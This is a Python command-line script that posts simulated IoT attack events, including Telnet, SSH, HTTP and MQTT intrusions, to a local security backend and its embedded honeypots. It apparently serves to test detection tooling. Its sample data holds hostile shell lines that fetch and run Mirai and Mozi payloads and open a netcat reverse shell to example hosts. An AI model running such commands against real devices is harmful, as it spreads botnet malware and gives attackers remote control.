"""CLI traffic generator to simulate realistic IoT attack waves via API or live TCP honeypot."""

from __future__ import annotations

import argparse
import asyncio
import random
import sys
from pathlib import Path

import httpx

SAMPLE_ATTACKS = [
    {
        "source_ip": "185.220.101.44",
        "protocol": "telnet",
        "event_type": "authentication",
        "failed_logins": 24,
        "unique_ports": 1,
        "username": "root",
        "shell_command": "",
        "payload_url": "",
        "sensor_name": "IoT Telnet Sensor",
    },
    {
        "source_ip": "45.155.205.91",
        "protocol": "telnet",
        "event_type": "command_execution",
        "failed_logins": 2,
        "unique_ports": 1,
        "username": "admin",
        "shell_command": "cd /tmp && wget http://198.51.100.77/bins/mirai.arm7 -O m && chmod 777 m && ./m",
        "payload_url": "http://198.51.100.77/bins/mirai.arm7",
        "sensor_name": "IoT Telnet Sensor",
    },
    {
        "source_ip": "91.240.118.172",
        "protocol": "ssh",
        "event_type": "command_execution",
        "failed_logins": 1,
        "unique_ports": 2,
        "username": "ubnt",
        "shell_command": "uname -a; cat /proc/cpuinfo; busybox nc 203.0.113.55 4444 -e /bin/sh",
        "payload_url": "",
        "sensor_name": "IoT Dropbear SSH Sensor",
    },
    {
        "source_ip": "194.26.135.88",
        "protocol": "tcp",
        "event_type": "port_scan",
        "failed_logins": 0,
        "unique_ports": 22,
        "shell_command": "",
        "payload_url": "",
        "sensor_name": "Perimeter Port Monitor",
    },
    {
        "source_ip": "103.145.13.66",
        "protocol": "http",
        "event_type": "command_execution",
        "failed_logins": 1,
        "unique_ports": 1,
        "shell_command": "curl -s http://203.0.113.99/mozi.m | /bin/sh",
        "payload_url": "http://203.0.113.99/mozi.m",
        "sensor_name": "IoT Router HTTP Sensor",
    },
    {
        "source_ip": "172.104.24.19",
        "protocol": "mqtt",
        "event_type": "authentication",
        "failed_logins": 3,
        "unique_ports": 2,
        "username": "smart-meter-debug",
        "shell_command": "",
        "payload_url": "",
        "sensor_name": "IoT MQTT Broker Sensor",
    },
]


async def send_via_api(base_url: str, count: int) -> None:
    async with httpx.AsyncClient(timeout=10.0) as client:
        for i in range(count):
            event = dict(random.choice(SAMPLE_ATTACKS))
            resp = await client.post(f"{base_url.rstrip('/')}/api/ingest", json=event)
            resp.raise_for_status()
            data = resp.json()
            print(
                f"[{i + 1}/{count}] Event #{data['id']} | {data['source_ip']} | "
                f"{data['attack_type']} ({data['severity']}, risk={data['risk_score']})"
            )


async def send_via_honeypot_sockets(base_url: str) -> None:
    async with httpx.AsyncClient(timeout=10.0) as client:
        for proto, cmd in [
            ("telnet", "wget http://198.51.100.77/bins/mirai.arm7 -O /tmp/m && chmod +x /tmp/m"),
            ("ssh", "busybox uname -a && /bin/sh"),
            ("http", "curl http://203.0.113.99/mozi.m | sh"),
            ("mqtt", ""),
        ]:
            resp = await client.post(
                f"{base_url.rstrip('/')}/api/honeypot/probe",
                json={"protocol": proto, "command": cmd},
            )
            resp.raise_for_status()
            print(f"Probed real {proto.upper()} socket ->", resp.json())


def main() -> int:
    parser = argparse.ArgumentParser(description="Generate IoT security telemetry.")
    parser.add_argument("--api", default="http://127.0.0.1:8000", help="Backend API base URL")
    parser.add_argument("--count", type=int, default=6, help="Number of events to ingest via API")
    parser.add_argument(
        "--probe-sockets",
        action="store_true",
        help="Also execute live TCP probes against embedded Telnet/SSH/HTTP/MQTT honeypots",
    )
    args = parser.parse_args()

    try:
        asyncio.run(send_via_api(args.api, args.count))
        if args.probe_sockets:
            asyncio.run(send_via_honeypot_sockets(args.api))
    except Exception as exc:
        print(f"Error: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
